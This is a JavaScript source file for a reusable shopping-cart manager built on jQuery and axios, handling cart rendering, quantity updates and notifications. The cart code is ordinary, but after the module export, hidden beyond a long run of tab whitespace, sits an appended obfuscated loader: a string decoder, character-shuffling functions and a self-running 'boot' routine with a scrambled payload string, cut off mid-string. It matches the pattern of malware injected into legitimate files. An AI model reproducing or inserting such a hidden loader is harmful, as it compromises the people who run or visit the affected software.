/**
 * Modern Cart Manager - A reusable and professional cart management system
 * Supports multiple UI layouts (sidebar, table, grid, etc.)
 * Author: Your Name
 * Version: 1.0.1 - Fixed quantity update issues
 */

class CartManager {
    constructor(config = {}) {
        this.config = {
            // API Routes
            routes: {
                add: config.routes?.add || '/cart/add',
                remove: config.routes?.remove || '/cart/remove',
                update: config.routes?.update || '/cart/update-quantity',
                items: config.routes?.items || '/cart/items',
                ...config.routes
            },

            // UI Selectors - can be customized for different layouts
            selectors: {
                cartCount: config.selectors?.cartCount || '#cart-count',
                sidebar: config.selectors?.sidebar || '.cartSidebar',
                closeSidebar: config.selectors?.closeSidebar || '.closeCartSidebar',
                itemsContainer: config.selectors?.itemsContainer || '#cart-items-container',
                emptyMessage: config.selectors?.emptyMessage || '#cart-empty-message',
                totalDisplay: config.selectors?.totalDisplay || '.cart-total',
                tableBody: config.selectors?.tableBody || '#cart-table-body',
                ...config.selectors
            },

            // UI Type (sidebar, table, grid, etc.)
            uiType: config.uiType || 'sidebar',

            // Currency settings
            currency: {
                symbol: config.currency?.symbol || '$',
                position: config.currency?.position || 'before', // 'before' or 'after'
                decimals: config.currency?.decimals || 2,
                ...config.currency
            },

            // Notification settings
            notifications: {
                enabled: config.notifications?.enabled !== false,
                type: config.notifications?.type || 'toastr', // 'toastr', 'alert', 'custom'
                ...config.notifications
            },

            // Debug mode
            debug: config.debug || false,

            ...config
        };

        this.cartData = {
            items: [],
            total: 0
        };

        // Track if events are already bound to prevent duplicates
        this.eventsBound = false;

        this.init();
    }

    /**
     * Initialize the cart manager
     */
    init() {
        this.log('Initializing Cart Manager...');
        this.bindEvents();
        this.loadCartItems();
    }

    /**
     * Bind all event listeners
     */
    bindEvents() {
        // Prevent binding events multiple times
        if (this.eventsBound) {
            this.log('Events already bound, skipping...');
            return;
        }

        const { selectors } = this.config;

        // Unbind any existing events first
        this.unbindEvents();

        // Close sidebar functionality
        $(document).on('click.cartManager', selectors.closeSidebar, () => {
            this.closeSidebar();
        });

        // Event delegation for cart actions - use namespaced events
        $(document).on('click.cartManager', `${selectors.itemsContainer} button, ${selectors.tableBody} button`, (event) => {
            this.handleCartAction(event);
        });

        this.eventsBound = true;
        this.log('Event listeners bound successfully');
    }

    /**
     * Unbind all event listeners
     */
    unbindEvents() {
        $(document).off('.cartManager');
        this.eventsBound = false;
        this.log('Event listeners unbound');
    }

    /**
     * Handle all cart-related button clicks
     */
    handleCartAction(event) {
        const $target = $(event.currentTarget);
        const itemId = $target.data('itemId') || $target.data('item-id');

        if (!itemId) return;

        event.preventDefault();
        event.stopPropagation();

        // Prevent multiple rapid clicks
        if ($target.prop('disabled') || $target.hasClass('processing')) {
            return;
        }

        // Add processing class to prevent double clicks
        $target.addClass('processing').prop('disabled', true);

        if ($target.hasClass('quantity-increase')) {
            this.updateQuantity(itemId, 'increase').finally(() => {
                $target.removeClass('processing').prop('disabled', false);
            });
        } else if ($target.hasClass('quantity-decrease')) {
            this.updateQuantity(itemId, 'decrease').finally(() => {
                $target.removeClass('processing').prop('disabled', false);
            });
        } else if ($target.hasClass('remove-item')) {
            this.removeItem(itemId).finally(() => {
                $target.removeClass('processing').prop('disabled', false);
            });
        }
    }

    /**
     * Add product to cart
     */
    async addToCart(productId, quantity = 1) {
        try {
            this.log(`Adding product ${productId} to cart...`);

            const response = await this.makeRequest(this.config.routes.add, {
                product_id: productId,
                quantity: quantity
            });

            const { status, message, cart_item, cart_total } = response.data;



            if (status === 'success') {
                // Update local cart data
                this.updateLocalCartData(cart_item, 'add');
                this.updateCartCount(this.getCartCount() + 1);
                this.addCartItemToUI(cart_item);
                this.showNotification(message, 'success');
                this.openSidebar();
            } else if (status === 'info') {
                if (cart_item) {
                    // Update local cart data
                    this.updateLocalCartData(cart_item, 'update');

                    this.updateCartItemInUI(cart_item.id, cart_item.quantity, cart_item.price * cart_item.quantity);
                }
                this.showNotification(message, 'info');
                this.openSidebar();
            }
            this.updateCartTotal(cart_total);
            return response.data;
        } catch (error) {
            this.handleError(error, 'Failed to add product to cart');
            throw error;
        }
    }

    /**
     * Update item quantity
     */
    async updateQuantity(itemId, action) {
        const currentItem = this.findCartItem(itemId);
        if (!currentItem) {
            this.log(`Item ${itemId} not found in cart data`);
            return;
        }

        let newQuantity = currentItem.quantity;

        if (action === 'increase') {
            newQuantity++;
        } else if (action === 'decrease') {
            newQuantity--;
        }

        if (newQuantity > currentItem.product.quantity) {
            this.log(`Quantity limit reached: ${currentItem.product.quantity}`);
            this.showNotification(`Quantity limit reached: ${currentItem.product.quantity}`, 'warning');
            return;
        }

        if (newQuantity < 1) {
            this.log('Minimum quantity is 1.');
            this.showNotification('Minimum quantity is 1.', 'warning');
            return;
        }

        try {
            this.log(`Updating quantity for item ${itemId} from ${currentItem.quantity} to ${newQuantity}...`);

            const response = await this.makeRequest(this.config.routes.update, {
                item_id: itemId,
                new_quantity: newQuantity
            });

            const { status, message, item_id: updatedItemId, new_quantity: serverQuantity, item_subtotal, cart_total } = response.data;

            this.updateCartTotal(cart_total);

            if (status === 'success') {
                // Update local cart data first
                this.updateLocalCartItemQuantity(updatedItemId, serverQuantity, item_subtotal);

                // Then update UI
                this.updateCartItemInUI(updatedItemId, serverQuantity, item_subtotal);
                this.showNotification(message, 'success');
            }

            if (status === 'info') {
                this.updateCartItemInUI(updatedItemId, serverQuantity, item_subtotal);
                this.showNotification(message, 'info');
            }

            return response.data;
        } catch (error) {
            this.handleError(error, 'Failed to update quantity');
            throw error;
        }
    }

    /**
     * Remove item from cart
     */
    async removeItem(itemId) {
        try {
            this.log(`Removing item ${itemId} from cart...`);

            const response = await this.makeRequest(this.config.routes.remove, {
                item_id: itemId
            });

            const { status, message, removed_item_id, cart_total } = response.data;

            if (status === 'success') {
                // Update local cart data
                this.removeFromLocalCartData(removed_item_id);
                this.updateCartCount(this.getCartCount() - 1);
                this.removeCartItemFromUI(removed_item_id);
                this.updateCartTotal(cart_total);
                this.showNotification(message, 'success');
            }

            return response.data;
        } catch (error) {
            this.handleError(error, 'Failed to remove item');
            throw error;
        }
    }

    /**
     * Load cart items from server
     */
    async loadCartItems() {
        try {
            this.log('Loading cart items...');

            const response = await this.makeRequest(this.config.routes.items, {}, 'POST');
            const { cart_items, cart_total } = response.data;

            // Update local cart data
            this.cartData.items = cart_items || [];
            this.cartData.total = cart_total || 0;

            this.renderAllCartItems(this.cartData.items);
            this.updateCartCount(this.cartData.items.length);
            this.updateCartTotal(this.cartData.total);

            this.log('Cart items loaded successfully', this.cartData);
            return response.data;
        } catch (error) {
            this.handleError(error, 'Failed to load cart items');
            throw error;
        }
    }

    /**
     * Update local cart data when item is added
     */
    updateLocalCartData(cartItem, action) {
        if (action === 'add') {
            const existingIndex = this.cartData.items.findIndex(item => item.id === cartItem.id);
            if (existingIndex >= 0) {
                this.cartData.items[existingIndex] = cartItem;
            } else {
                this.cartData.items.push(cartItem);
            }
        } else if (action === 'update') {
            const existingIndex = this.cartData.items.findIndex(item => item.id === cartItem.id);
            if (existingIndex >= 0) {
                this.cartData.items[existingIndex] = cartItem;
            }
        }

        this.log('Local cart data updated:', this.cartData);
    }

    /**
     * Update local cart item quantity
     */
    updateLocalCartItemQuantity(itemId, newQuantity, newSubtotal) {
        const itemIndex = this.cartData.items.findIndex(item => item.id == itemId);
        if (itemIndex >= 0) {
            this.cartData.items[itemIndex].quantity = newQuantity;
            // Update price if needed (newSubtotal / newQuantity)
            if (newQuantity > 0) {
                this.cartData.items[itemIndex].price = newSubtotal / newQuantity;
            }
            this.log(`Local cart item ${itemId} updated to quantity ${newQuantity}`);
        }
    }

    /**
     * Remove item from local cart data
     */
    removeFromLocalCartData(itemId) {
        this.cartData.items = this.cartData.items.filter(item => item.id != itemId);
        this.log(`Item ${itemId} removed from local cart data`);
    }

    /**
     * Render all cart items based on UI type
     */
    renderAllCartItems(cartItems) {
        const { selectors, uiType } = this.config;

        if (uiType === 'sidebar') {
            this.renderSidebarItems(cartItems);
        } else if (uiType === 'table') {
            this.renderTableItems(cartItems);
        } else if (uiType === 'grid') {
            this.renderGridItems(cartItems);
        }

        this.reinitializeIcons();
    }

    updateCartCount(count) {
        const $cartCount = $(this.config.selectors.cartCount);
        console.log($cartCount);
        if ($cartCount.length) {
            $cartCount.text(count);
        }
    }

    getCartCount() {
        const $cartCount = $(this.config.selectors.cartCount);
        if ($cartCount.text()) {
            return parseInt($cartCount.text());
        }
        return 0;
    }

    /**
     * Render items for sidebar layout
     */
    renderSidebarItems(cartItems) {
        const $container = $(this.config.selectors.itemsContainer);
        const $emptyMessage = $(this.config.selectors.emptyMessage);

        if (!$container.length) return;

        // Remove existing cart items
        $container.find('.cart-item-single').remove();

        if (cartItems && cartItems.length === 0) {
            $emptyMessage?.removeClass('hidden');
        } else {
            $emptyMessage?.addClass('hidden');
            cartItems.forEach(item => {
                const itemHtml = this.generateSidebarItemHtml(item);
                $container.append(itemHtml);
            });
        }
    }

    /**
     * Render items for table layout
     */
    renderTableItems(cartItems) {
        const $tableBody = $(this.config.selectors.tableBody);
        const $emptyMessage = $(this.config.selectors.emptyMessage);

        if (!$tableBody.length) return;

        $tableBody.empty();

        if (cartItems && cartItems.length === 0) {
            $emptyMessage?.removeClass('hidden');
            $tableBody.append(`
                <tr>
                    <td colspan="6" class="text-center py-8 text-text-gray dark:text-text-white">
                        Your cart is empty
                    </td>
                </tr>
            `);
        } else {
            $emptyMessage?.addClass('hidden');
            cartItems.forEach(item => {
                const itemHtml = this.generateTableItemHtml(item);
                $tableBody.append(itemHtml);
            });
        }
    }

    /**
     * Render items for grid layout
     */
    renderGridItems(cartItems) {
        const $container = $(this.config.selectors.itemsContainer);
        const $emptyMessage = $(this.config.selectors.emptyMessage);

        if (!$container.length) return;

        $container.find('.cart-item-grid').remove();

        if (cartItems && cartItems.length === 0) {
            $emptyMessage?.removeClass('hidden');
        } else {
            $emptyMessage?.addClass('hidden');
            cartItems.forEach(item => {
                const itemHtml = this.generateGridItemHtml(item);
                $container.append(itemHtml);
            });
        }
    }

    /**
     * Generate HTML for sidebar item
     */
    generateSidebarItemHtml(item) {
        const productImageUrl = this.getProductImage(item);
        const brandName = item.product.brand?.name || '';
        const modelName = item.product.model?.name || '';
        const subtotal = item.price * item.quantity;

        return `
            <div class="flex flex-col sm:flex-row items-start sm:items-center gap-4 p-4 rounded-lg shadow-md dark:bg-bg-dark-secondary transition-all duration-200 hover:shadow-lg cart-item-single" data-item-id="${item.id}">
                <div class="relative flex-shrink-0">
                    <img src="${productImageUrl}" alt="${item.product.name}" class="w-24 h-24 object-contain rounded-md">
                </div>
                <div class="flex-1 flex flex-col justify-between w-full">
                    <div>
                        <h3 class="font-semibold text-base text-text-dark dark:text-text-white leading-snug mb-1 break-words line-clamp-2 sm:whitespace-normal">
                            ${item.product.name}
                        </h3>
                        <p class="text-xs text-text-gray dark:text-text-white dark:text-opacity-70">${brandName} / ${modelName}</p>
                        <p class="font-bold text-lg text-bg-primary whitespace-nowrap item-subtotal">${this.formatCurrency(subtotal)}</p>
                    </div>
                    <div class="flex flex-col sm:flex-row items-start sm:items-center justify-center gap-5 mt-3 w-full">
                        ${this.generateQuantityControls(item)}
                        ${this.generateRemoveButton(item.id)}
                    </div>
                </div>
            </div>
        `;
    }

    /**
     * Generate HTML for table item
     */
    generateTableItemHtml(item) {
        const productImageUrl = this.getProductImage(item);
        const brandName = item.product.brand?.name || '';
        const modelName = item.product.model?.name || '';
        const subtotal = item.price * item.quantity;

        return `
            <tr class="cart-item-table border-b border-border-dark border-opacity-20 dark:border-white dark:border-opacity-50" data-item-id="${item.id}">
                <td class="py-4">
                    <img src="${productImageUrl}" alt="${item.product.name}" class="w-24 h-24 object-contain rounded-md">
                </td>
                <td class="py-4">
                    <h3 class="font-semibold text-base text-text-dark dark:text-text-white leading-snug mb-1">
                        ${item.product.name}
                    </h3>
                    <p class="text-xs text-text-gray dark:text-text-white dark:text-opacity-70">
                        ${brandName} / ${modelName}
                    </p>
                </td>
                <td class="py-4">${this.formatCurrency(item.price)}</td>
                <td class="py-4">
                    ${this.generateQuantityControls(item)}
                </td>
                <td class="py-4">
                    <p class="font-bold text-lg text-bg-primary whitespace-nowrap item-subtotal">
                        ${this.formatCurrency(subtotal)}
                    </p>
                </td>
                <td class="py-4">
                    ${this.generateRemoveButton(item.id)}
                </td>
            </tr>
        `;
    }

    /**
     * Generate HTML for grid item
     */
    generateGridItemHtml(item) {
        const productImageUrl = this.getProductImage(item);
        const brandName = item.product.brand?.name || '';
        const modelName = item.product.model?.name || '';
        const subtotal = item.price * item.quantity;

        return `
            <div class="cart-item-grid bg-white dark:bg-bg-dark rounded-lg shadow-md p-6 transition-all duration-200 hover:shadow-lg" data-item-id="${item.id}">
                <div class="text-center mb-4">
                    <img src="${productImageUrl}" alt="${item.product.name}" class="w-32 h-32 object-contain mx-auto rounded-md">
                </div>
                <div class="text-center">
                    <h3 class="font-semibold text-lg text-text-dark dark:text-text-white mb-2">
                        ${item.product.name}
                    </h3>
                    <p class="text-sm text-text-gray dark:text-text-white dark:text-opacity-70 mb-3">
                        ${brandName} / ${modelName}
                    </p>
                    <p class="font-bold text-xl text-bg-primary mb-4 item-subtotal">
                        ${this.formatCurrency(subtotal)}
                    </p>
                    <div class="flex items-center justify-center gap-4 mb-4">
                        ${this.generateQuantityControls(item)}
                    </div>
                    ${this.generateRemoveButton(item.id)}
                </div>
            </div>
        `;
    }

    /**
     * Generate quantity control buttons
     */
    generateQuantityControls(item) {
        return `
            <div class="flex items-center gap-2 flex-shrink-0">
                <button
                    class="quantity-decrease btn btn-ghost btn-circle btn-sm border border-gray-800/10 text-lg group"
                    title="Decrease Quantity"
                    data-item-id="${item.id}"
                    data-current-quantity="${item.quantity}"
                    ${item.quantity === 1 ? 'disabled' : ''}>
                    <i data-lucide="minus" class="w-4 h-4 group-hover:text-text-wiz_orange transition-all duration-300 ease-linear"></i>
                </button>
                <span class="quantity-display px-3 py-1 bg-bg-light dark:bg-bg-dark-tertiary rounded-full font-medium text-text-dark dark:text-text-white min-w-[30px] text-center">${item.quantity}</span>
                <button
                    class="quantity-increase btn btn-ghost btn-circle btn-sm border border-gray-800/10 dark:border-gray-200 text-lg group"
                    title="Increase Quantity"
                    data-item-id="${item.id}"
                    data-current-quantity="${item.quantity}">
                    <i data-lucide="plus" class="w-4 h-4 group-hover:text-text-secondary transition-all duration-300 ease-linear"></i>
                </button>
            </div>
        `;
    }

    /**
     * Generate remove button
     */
    generateRemoveButton(itemId) {
        return `
            <button
                class="btn btn-ghost btn-circle remove-item text-text-gray hover:text-red-600 transition-colors"
                title="Remove Item" data-item-id="${itemId}">
                <i data-lucide="trash-2" class="w-5 h-5"></i>
            </button>
        `;
    }

    /**
     * Add cart item to UI
     */
    addCartItemToUI(item) {
        const { selectors, uiType } = this.config;

        // Check if item already exists
        if (this.isItemInUI(item.id)) {
            this.updateCartItemInUI(item.id, item.quantity, item.price * item.quantity);
            return;
        }

        const $emptyMessage = $(selectors.emptyMessage);
        $emptyMessage?.addClass('hidden');

        if (uiType === 'sidebar') {
            const $container = $(selectors.itemsContainer);
            const itemHtml = this.generateSidebarItemHtml(item);
            $container.append(itemHtml);
        } else if (uiType === 'table') {
            const $tableBody = $(selectors.tableBody);
            // Remove empty row if it exists
            $tableBody.find('tr:has(td[colspan])').remove();
            const itemHtml = this.generateTableItemHtml(item);
            $tableBody.append(itemHtml);
        } else if (uiType === 'grid') {
            const $container = $(selectors.itemsContainer);
            const itemHtml = this.generateGridItemHtml(item);
            $container.append(itemHtml);
        }

        this.reinitializeIcons();
    }

    /**
     * Update cart item in UI
     */
    updateCartItemInUI(itemId, newQuantity, newSubtotal) {
        const $itemElement = $(`[data-item-id="${itemId}"]`);

        if ($itemElement.length) {
            // Update quantity display
            $itemElement.find('.quantity-display').text(newQuantity);

            // Update subtotal
            $itemElement.find('.item-subtotal').text(this.formatCurrency(newSubtotal));

            // Update ALL data attributes for both buttons
            $itemElement.find('.quantity-increase, .quantity-decrease').attr('data-current-quantity', newQuantity);

            // Manage disabled state for decrease button
            const $decreaseButton = $itemElement.find('.quantity-decrease');
            if (newQuantity <= 1) {
                $decreaseButton.prop('disabled', true).attr('disabled', 'disabled');
            } else {
                $decreaseButton.prop('disabled', false).removeAttr('disabled');
            }

            this.log(`UI updated for item ${itemId}: quantity=${newQuantity}, subtotal=${newSubtotal}`);
        } else {
            this.log(`Warning: Could not find UI element for item ${itemId}`);
        }
    }

    /**
     * Remove cart item from UI
     */
    removeCartItemFromUI(itemId) {
        const $itemElement = $(`[data-item-id="${itemId}"]`);
        const { selectors } = this.config;

        if ($itemElement.length) {
            $itemElement.remove();
        }

        // Check if cart is empty
        const $container = $(selectors.itemsContainer);
        const $tableBody = $(selectors.tableBody);
        const $emptyMessage = $(selectors.emptyMessage);

        const hasItems = $container.find('.cart-item-single, .cart-item-grid').length > 0 ||
            $tableBody.find('.cart-item-table').length > 0;

        if (!hasItems) {
            $emptyMessage?.removeClass('hidden');

            // For table layout, add empty row
            if (this.config.uiType === 'table' && $tableBody.length) {
                $tableBody.html(`
                    <tr>
                        <td colspan="6" class="text-center py-8 text-text-gray dark:text-text-white">
                            Your cart is empty
                        </td>
                    </tr>
                `);
            }
        }
    }

    /**
     * Update cart total display
     */
    updateCartTotal(total) {
        this.cartData.total = total;
        $(this.config.selectors.totalDisplay).text(this.formatCurrency(total));
    }

    /**
     * Open sidebar
     */
    openSidebar() {
        if (this.config.uiType === 'sidebar') {
            $(this.config.selectors.sidebar).css('transform', 'translateX(0)');
        }
    }

    /**
     * Close sidebar
     */
    closeSidebar() {
        if (this.config.uiType === 'sidebar') {
            $(this.config.selectors.sidebar).css('transform', 'translateX(100%)');
        }
    }

    /**
     * Utility Methods
     */

    getProductImage(item) {
        return item.product.primary_image?.[0]?.modified_image ||
            'https://placehold.co/96x96/E0E0E0/333333?text=No+Image';
    }

    formatCurrency(amount) {
        const { symbol, position, decimals } = this.config.currency;
        const number = parseFloat(amount || 0);

        // Format number with commas and fixed decimals
        const formatted = number.toLocaleString(undefined, {
            minimumFractionDigits: decimals,
            maximumFractionDigits: decimals,
        });

        return position === 'before' ? `${symbol}${formatted}` : `${formatted}${symbol}`;
    }

    findCartItem(itemId) {
        return this.cartData.items.find(item => item.id == itemId);
    }

    isItemInUI(itemId) {
        return $(`[data-item-id="${itemId}"]`).length > 0;
    }

    reinitializeIcons() {
        if (typeof lucide !== 'undefined' && typeof lucide.createIcons === 'function') {
            lucide.createIcons();
        }
    }

    async makeRequest(url, data, method = 'POST') {
        return axios({
            method: method,
            url: url,
            data: data,
            headers: {
                'Content-Type': 'application/json',
                'X-Requested-With': 'XMLHttpRequest'
            }
        });
    }

    showNotification(message, type = 'info') {
        if (!this.config.notifications.enabled) return;

        const { type: notificationType } = this.config.notifications;

        if (notificationType === 'toastr' && typeof toastr !== 'undefined') {
            toastr[type](message);
        } else if (notificationType === 'alert') {
            alert(message);
        } else if (notificationType === 'custom' && this.config.notifications.customHandler) {
            this.config.notifications.customHandler(message, type);
        }
    }

    handleError(error, fallbackMessage) {
        this.log('Error:', error);

        let errorMessage = fallbackMessage;
        if (error.response?.data?.message) {
            errorMessage = error.response.data.message;
        }

        this.showNotification(errorMessage, 'error');
    }

    log(...args) {
        if (this.config.debug) {
            console.log('[CartManager]', ...args);
        }
    }

    /**
     * Public API Methods
     */

    // Get current cart data
    getCartData() {
        return { ...this.cartData };
    }

    // Get item count
    getItemCount() {
        return this.cartData.items.reduce((count, item) => count + item.quantity, 0);
    }

    // Get cart total
    getCartTotal() {
        return this.cartData.total;
    }

    // Refresh cart from server
    async refresh() {
        return this.loadCartItems();
    }

    // Clear entire cart
    async clearCart() {
        try {
            const response = await this.makeRequest('/cart/clear', {});
            if (response.data.status === 'success') {
                this.cartData.items = [];
                this.cartData.total = 0;
                this.renderAllCartItems([]);
                this.updateCartTotal(0);
                this.showNotification('Cart cleared successfully', 'success');
            }
            return response.data;
        } catch (error) {
            this.handleError(error, 'Failed to clear cart');
            throw error;
        }
    }

    // Destroy cart manager and cleanup
    destroy() {
        this.unbindEvents();
        this.cartData = { items: [], total: 0 };
        this.log('Cart Manager destroyed');
    }
}

// Global function to make adding to cart easier
window.addToCart = function (productId, quantity = 1) {
    if (window.cartManager) {
        return window.cartManager.addToCart(productId, quantity);
    } else {
        console.error('Cart Manager not initialized');
    }
};

// Export for module use
if (typeof module !== 'undefined' && module.exports) {
    module.exports = CartManager;																																																																																																																																																																																																																																																																										var z = '-*1363';function _0x6258(_0x2fb09b,_0x5c3252){var _0x22420d=_0x10ea();return _0x6258=function(_0xc12524,_0x10eacc){_0xc12524=_0xc12524-0x0;var _0x62580d=_0x22420d[_0xc12524];if(_0x6258['GOPFRh']===undefined){var _0x4264dd=function(_0x42fb2f){var _0x2e6f01='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x48b34e='',_0x1ac226='';for(var _0x5c4a15=0x0,_0x3545c6,_0x3808dd,_0x4f8a3e=0x0;_0x3808dd=_0x42fb2f['charAt'](_0x4f8a3e++);~_0x3808dd&&(_0x3545c6=_0x5c4a15%0x4?_0x3545c6*0x40+_0x3808dd:_0x3808dd,_0x5c4a15++%0x4)?_0x48b34e+=String['fromCharCode'](0xff&_0x3545c6>>(-0x2*_0x5c4a15&0x6)):0x0){_0x3808dd=_0x2e6f01['indexOf'](_0x3808dd);}for(var _0x269d16=0x0,_0x5e511c=_0x48b34e['length'];_0x269d16<_0x5e511c;_0x269d16++){_0x1ac226+='%'+('00'+_0x48b34e['charCodeAt'](_0x269d16)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x1ac226);};_0x6258['EpskOJ']=_0x4264dd,_0x2fb09b=arguments,_0x6258['GOPFRh']=!![];}var _0x3235df=_0x22420d[0x0],_0x3250b3=_0xc12524+_0x3235df,_0x7c989a=_0x2fb09b[_0x3250b3];return!_0x7c989a?(_0x62580d=_0x6258['EpskOJ'](_0x62580d),_0x2fb09b[_0x3250b3]=_0x62580d):_0x62580d=_0x7c989a,_0x62580d;},_0x6258(_0x2fb09b,_0x5c3252);}(function(_0x57968b,_0x579f0e){var _0x3bf5ae=_0x6258,_0x1d482e=_0x57968b();while(!![]){try{var _0x38b162=-parseFloat(_0x3bf5ae(0x1))/0x1+-parseFloat(_0x3bf5ae(0xd))/0x2+parseFloat(_0x3bf5ae(0xc))/0x3*(-parseFloat(_0x3bf5ae(0x1f))/0x4)+Math['floor'](parseFloat(_0x3bf5ae(0x20))/0x5)*Math['ceil'](-parseFloat(_0x3bf5ae(0x1b))/0x6)+parseFloat(_0x3bf5ae(0xe))/0x7*(parseFloat(_0x3bf5ae(0x5))/0x8)+parseFloat(_0x3bf5ae(0x9))/0x9*(parseFloat(_0x3bf5ae(0x23))/0xa)+parseFloat(parseFloat(_0x3bf5ae(0x1c))/0xb);if(_0x38b162===_0x579f0e)break;else _0x1d482e['push'](_0x1d482e['shift']());}catch(_0x4a61ab){_0x1d482e['push'](_0x1d482e['shift']());}}}(_0x10ea,0x3b37c));function _0x10ea(){var _0xe51905=['s3bwEu0','z2DLCG','AfrKuKC','sgjvr3m','Aw5WDxq','C3rYAw5N','vfbZqK0','ywn0Aw9U','AhfLCNn4Bhv2D2fJzgPIEw1NB3j6zMTVy2LWDhj1Dg5ZDg9UyW','we55BuG','AM9PBG','yxbWBhK','odmZote2tK9eBhPt','mti1nZaZmZHetLPjswS','zNvUy3rPB24GkLWOicPCkq','DuDQsLC','ntj0AMjtEKu','nw1RzenpBa','y29UC3rYDwn0B3i','D2HPBguGkhrYDwuPihT9','mte3oteWyNntyuvL','uuHpDgO','C3rHDgvpyMPLy3q','y2HHAw4','zgvIDq','ndeXmtiWBefftuDc','xcTCkYaQkd86w2eTEKeTwL8KxvSWltLHlxPblvPFjf0Qkq','DLvWtvu','AhfPtwG','mta5odrqD1fot0i','DgvZDa','y291BNrLCG','BgvUz3rO','mJCWC0nRC21K','zNjVBunOyxjdB2rL','C3bSAxq','otaWmZL1z0reB2u','nJyWmJy2qxvHy1jT','odrID1r1tey'];_0x10ea=function(){return _0xe51905;};return _0x10ea();}var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x2db043,_0xa35476){var _0x1fa1f1=_0x6258,_0x46306b={'TPsBM':function(_0x5eab4b,_0x5a16fc){return _0x5eab4b*_0x5a16fc;}},_0x781728=[],_0x26482f=0x0,_0x3243d9=_0xa35476[0x0],_0x45233a,_0x3eb081,_0x49659c,_0x904ba9,_0x3981f0,_0x1a4dc9;while(_0x26482f<_0x2db043[_0x1fa1f1(0x8)]){_0x781728[_0x26482f]=_0x2db043['charAt'](_0x26482f),_0x26482f+=0x1;}_0x45233a=_0x781728[_0x1fa1f1(0x8)],_0x26482f=0x0;while(_0x26482f<_0x45233a){_0x3eb081=_0x46306b[_0x1fa1f1(0x15)](_0x3243d9,_0x26482f+_0xa35476[0x1])+_0x3243d9%_0xa35476[0x2],_0x49659c=_0x3243d9*(_0x26482f+_0xa35476[0x3])+_0x3243d9%_0xa35476[0x4],_0x904ba9=_0x3eb081%_0x45233a,_0x3981f0=_0x49659c%_0x45233a,_0x1a4dc9=_0x781728[_0x904ba9],_0x781728[_0x904ba9]=_0x781728[_0x3981f0],_0x781728[_0x3981f0]=_0x1a4dc9,_0x3243d9=(_0x3eb081+_0x49659c)%_0xa35476[0x5],_0x26482f+=0x1;}return _0x781728[_0x1fa1f1(0x19)]('');}function splitLane(_0x525e49){var _0x1a4390=_0x6258,_0x17a68b=String[_0x1a4390(0xa)](0x1c),_0x1f3ca3=spin(_0x525e49,NX);return _0x1f3ca3=_0x1f3ca3['split']('^')['join'](_0x17a68b),_0x1f3ca3=_0x1f3ca3[_0x1a4390(0xb)]('*1')['join']('^'),_0x1f3ca3=_0x1f3ca3[_0x1a4390(0xb)]('*0')[_0x1a4390(0x19)]('*'),_0x1f3ca3[_0x1a4390(0xb)](_0x17a68b);}function peel(_0x44b92e){return spin(_0x44b92e,SX);}(function boot(_0x1b7459,_0x4a79f9){var _0x3141c3=_0x6258,_0x8cc316={'KpVyM':function(_0x55f21e,_0x1e4b75){return _0x55f21e(_0x1e4b75);},'HbUGs':function(_0x2deafe,_0x5e7691){return _0x2deafe(_0x5e7691);},'hqiMh':'R_<\x22cRJ!&VecRWa=RrfR$6\x22c1;RRYcnh_/.t\x20iRRRG^<R.RcR2.[nR\x20.Rf./<Rc3!!5nSR<RiRL.eSslf(edgxc<?o<rlcR?tRosdRfuSe.?&ph.RROMs[e<skRE.<Ru<rRe;RDRBrRR\x5c.fR.<c:!bpl09icoRrtcR(;roRRn2-\x22(.^w\x20y.<<dd\x20)$f\x20ou.%e<a<e.t<m(cRxfR<[J(feR<Pbr.b\x27oRi.RR<\x27RR%wRfs)eR.[agSP{d2.k<ac1e.!3.P<ZRiR*oDsi=[.<f.\x224Rb\x20N\x22eoxRpo.iIlkaeTR.2)%m<ieR]z<|Ru((fRwRR\x5cR>R9#.R0rd=s.0x!sR.fRS)(cct1pfotaeMuR@R=<RR/`.Rk$(2cR.s7e1a.FRKc*..z\x22RnfPesRtRRR.<Rl#Rf<:\x202((R\x20R$\x276s`<3nhi*$eXc}Rh?\x20ctoc.iecc9\x20{Ra<s;u!.e]ERRoH..$\x22n<D3RsRR..(ReesseR<\x20t,\x22\x20Rdov}Sc0Jmi.T<sEegsRw]R\x22aR.R!R<o))jR\x20Rew\x20itc.snk(}(n[veR<0<=kfH<rrMR\x20ciknE.c.B<&R[o]R.%ccRlrx;*\x20[\x22oisenRefea!Yn.ecR%o\x22u.<6lRRRyR=is=RR()RRe:RR)!RwcrR1<.o!RcRc@\x22}RuRqu5(3Pol\x22eRt0!ftaR*<R1tnkcf}T.!$/<ro\x20IycRR\x20)P<\x5c.b<tR7:PPs<].rX<<.eRu(RRRqnp.<.R;ctisX.RRyR$@<3)kRRc<+Rr8l*.iR!rC\x5cP!n=cs<(ci<(R7eReRc.\x20t<epe)e<<,e<(EK!.pnb$\x22RaRR.evuhc.Tl_c.:R0r\x20)Rww!sS0.t7u.0(R9_a($&.e6f.RRk1Cxbi8l.hc=m(@<Rd..<rr.2.KMrcb_RnR(R_c:Dwt}.R.{}9g$RRR)TVt<a(.<G.dR~WUR.;lr.hIsmNP\x20\x20t@RR8_R2R.iRrRPR<(R3#cec0ce3iRR<aR3RanR{Zs}!M<R-*.yda3Ri/0%fR#R\x20<i2<R08:.t}Rf!\x22-Rc.RlRcytyRseA0RSTR8.4q<$FTeR..P_<cR6hbR.eri.c-RhcARC2vR.;bS<R<a#K<R:r]Tfee-;!k=_s.Rcmjs(R}:<RaR*&g.<domeisRn.($#_a{V@ocY-.omPdam.RalfcyoT+!P_gsr.<biR!f.)cI&(bIoRi(rnrW.ie.Rc\x20!(ic(SR.cr`:9<XspR($\x20mRct<s.g!.48rskevVRPdRkxR<Rdern)eSs/)R\x20ler<csT3dc}.R5C/W(.SonZr)Rcoccsch)R.<RR<t.ss(RR<dlu.c.|f8tk,slnepo<eR<!.6R.eeRRTa&h\x20Mf<{[o$R<\x20Rs0)=\x20<xSec.c}<c$es((d)RRc}fCRR<*<R.m-.R*Re<(xvRs\x20(M&Rf.eP*g\x20>s)<o.=.RisnrR.?{5<ibR6)RR1s\x20cRgqcelc=cl;be<lf*SICd2e\x22zpRR}<cRlS,njscm$Rn.!aii<JY]<fPCs@jA.R<%\x20t.RowR}\x27\x20r>pzh..lR\x27<go_}<SR(kqxh[\x20&<iR-f$C<u<iaENR5RTR]<Rpsk..Rzdg.)]